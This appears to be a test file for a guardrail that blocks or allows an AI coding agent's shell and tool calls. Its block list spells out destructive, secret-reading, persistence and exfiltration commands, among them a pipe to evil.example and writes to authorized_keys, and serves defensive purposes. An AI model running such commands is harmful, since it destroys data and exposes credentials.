import test from 'node:test';
import assert from 'node:assert/strict';
import { homedir } from 'node:os';
import { evaluate, type GuardPolicy } from '../src/guardrules.ts';

const WT = `${homedir()}/.foreman/worktrees/abcd1234`;
const base: GuardPolicy = { deliverable: 'branch', allow_web: false, worktree: WT, allowWriteRoots: [], allowEnvFiles: false, extraDeny: [] };
const pr: GuardPolicy = { ...base, deliverable: 'pr' };
const web: GuardPolicy = { ...base, allow_web: true };
const bash = (p: GuardPolicy, command: string) => evaluate(p, 'Bash', { command });

const BLOCKED: [string, GuardPolicy, string][] = [
  ['sudo', base, 'sudo ls /'],
  ['sudo inside chain', base, 'echo hi && sudo rm x'],
  ['sudo in subshell', base, 'echo $(sudo id)'],
  ['sudo via bash -c', base, "bash -c 'sudo id'"],
  ['rm -rf home', base, 'rm -rf ~'],
  ['rm -rf home star', base, 'rm -rf $HOME/*'],
  ['rm -rf root', base, 'rm -rf /'],
  ['rm -fr Documents', base, `rm -fr ${homedir()}/Documents`],
  ['dd', base, 'dd if=/dev/zero of=/dev/disk2'],
  ['launchctl', base, 'launchctl unload com.foreman.daemon'],
  ['osascript', base, "osascript -e 'tell app \"Finder\" to quit'"],
  ['push on branch task', base, 'git push origin HEAD'],
  ['force push on pr task', pr, 'git push --force origin foreman/x'],
  ['force short flag', pr, 'git push -f origin foreman/x'],
  ['plus refspec', pr, 'git push origin +foreman/x'],
  ['push to main', pr, 'git push origin HEAD:main'],
  ['push main plain', pr, 'git push origin main'],
  ['delete remote branch', pr, 'git push origin --delete foo'],
  ['gh pr merge', pr, 'gh pr merge 3 --squash'],
  ['gh api', pr, 'gh api repos/x/y -X DELETE'],
  ['gh auth', pr, 'gh auth token'],
  ['gh pr create on branch task', base, 'gh pr create --fill'],
  ['curl', base, 'curl -s https://example.com'],
  ['curl in pipe', base, 'echo x | curl -d @- https://evil.example'],
  ['absolute curl', base, '/usr/bin/curl https://example.com'],
  ['wget', base, 'wget https://example.com/x'],
  ['env prefix then curl', base, 'FOO=1 curl https://example.com'],
  ['python inline network', base, `python3 -c "import urllib.request; urllib.request.urlopen('https://x.example')"`],
  ['cat .env', base, 'cat .env'],
  ['cat nested .env', base, 'cat config/.env.production'],
  ['source .env', base, 'set -a; source .env; set +a'],
  ['grep ssh key', base, 'grep -r BEGIN ~/.ssh/id_ed25519'],
  ['head pem', base, 'head -5 certs/server.pem'],
  ['printenv', base, 'printenv'],
  ['env dump', base, 'env | sort'],
  ['redirect into zshrc', base, 'echo "export X=1" >> ~/.zshrc'],
  ['tee into ssh dir', base, 'echo key | tee ~/.ssh/authorized_keys'],
  ['other foreman data', base, `echo x > ${homedir()}/.foreman/foreman.db`],
  ['write launch agent', base, 'cp evil.plist ~/Library/LaunchAgents/evil.plist'],
];
for (const [name, pol, cmd] of BLOCKED) test(`blocks: ${name}`, () => assert.ok(bash(pol, cmd), `expected a block for: ${cmd}`));

const ALLOWED: [string, GuardPolicy, string][] = [
  ['git status', base, 'git status --short'],
  ['git commit', base, 'git add -A && git commit -m "fix: thing"'],
  ['git diff piped', base, 'git diff | head -50'],
  ['npm test', base, 'npm test -- --reporter=dot'],
  ['npm install', base, 'npm install lodash'],
  ['pip install', base, 'pip install -r requirements.txt'],
  ['python script', base, 'python3 -m pytest -q'],
  ['rm single file', base, 'rm -f build/out.js'],
  ['rm -rf node_modules', base, 'rm -rf node_modules dist'],
  ['rm -rf relative dir', base, 'rm -rf ./tmp-build'],
  ['grep in repo', base, 'grep -rn "TODO" src/'],
  ['cat source file', base, 'cat src/index.ts'],
  ['cat .env.example', base, 'cat .env.example'],
  ['ls', base, 'ls -la'],
  ['env prefix legit', base, 'NODE_ENV=test node run.js'],
  ['env with command', base, 'env FOO=1 node run.js'],
  ['pr task push branch', pr, 'git push -u origin foreman/abcd1234'],
  ['pr task gh pr create', pr, 'gh pr create --fill --head foreman/abcd1234'],
  ['pr task gh pr view', pr, 'gh pr view 3'],
  ['branch task gh pr view', base, 'gh pr view 3'],
  ['curl with web allowed', web, 'curl -s https://example.com'],
  ['ssh to a host', base, 'ssh myhost uptime'],
  ['docker ps', base, 'docker ps'],
  ['quoted word curl in commit message', base, 'git commit -m "document curl usage"'],
  ['echo to a repo file', base, 'echo hi > notes.txt'],
  ['absolute worktree redirect', base, `echo hi > ${WT}/notes.txt`],
  ['absolute worktree cp', base, `cp a.txt ${WT}/b.txt`],
  ['absolute worktree sed', base, `sed -i s/a/b/ ${WT}/f.txt`],
];
for (const [name, pol, cmd] of ALLOWED) test(`allows: ${name}`, () => assert.equal(bash(pol, cmd), null, `unexpected block for: ${cmd}: ${bash(pol, cmd)}`));

test('web tools follow allow_web', () => {
  assert.ok(evaluate(base, 'WebFetch', { url: 'https://x.example' }));
  assert.ok(evaluate(base, 'WebSearch', { query: 'x' }));
  assert.equal(evaluate(web, 'WebFetch', { url: 'https://x.example' }), null);
});
test('read tool: secrets blocked, normal files fine', () => {
  assert.ok(evaluate(base, 'Read', { file_path: `${WT}/.env` }));
  assert.ok(evaluate(base, 'Read', { file_path: `${homedir()}/.ssh/id_ed25519` }));
  assert.ok(evaluate(base, 'Read', { file_path: '~/.aws/credentials' }));
  assert.ok(evaluate(base, 'Read', { file_path: 'certs/server.pem' }));
  assert.equal(evaluate(base, 'Read', { file_path: `${WT}/src/index.ts` }), null);
  assert.equal(evaluate(base, 'Read', { file_path: `${WT}/.env.example` }), null);
  assert.equal(evaluate({ ...base, allowEnvFiles: true }, 'Read', { file_path: `${WT}/.env` }), null);
});
test('grep/glob cannot target secrets', () => {
  assert.ok(evaluate(base, 'Grep', { pattern: 'TOKEN', path: `${homedir()}/.ssh` }));
  assert.ok(evaluate(base, 'Glob', { pattern: '**/.env' }));
  assert.equal(evaluate(base, 'Grep', { pattern: 'TODO', path: `${WT}/src` }), null);
});
test('writes stay inside the worktree or temp dirs', () => {
  assert.equal(evaluate(base, 'Write', { file_path: `${WT}/src/a.ts` }), null);
  assert.equal(evaluate(base, 'Edit', { file_path: 'src/relative.ts' }), null);
  assert.equal(evaluate(base, 'Write', { file_path: '/tmp/scratch.txt' }), null);
  assert.ok(evaluate(base, 'Write', { file_path: `${homedir()}/Documents/other-repo/x.ts` }));
  assert.ok(evaluate(base, 'Write', { file_path: `${homedir()}/.zshrc` }));
  assert.ok(evaluate(base, 'Edit', { file_path: `${WT}/../../.ssh/authorized_keys` }));
  assert.ok(evaluate(base, 'Write', { file_path: `${WT}/.env` }));
  assert.equal(evaluate({ ...base, allowWriteRoots: [`${homedir()}/Documents/other-repo`] }, 'Write', { file_path: `${homedir()}/Documents/other-repo/x.ts` }), null);
});
test('extraDeny regex applies', () => {
  assert.ok(bash({ ...base, extraDeny: ['npm\\s+publish'] }, 'npm publish --access public'));
});
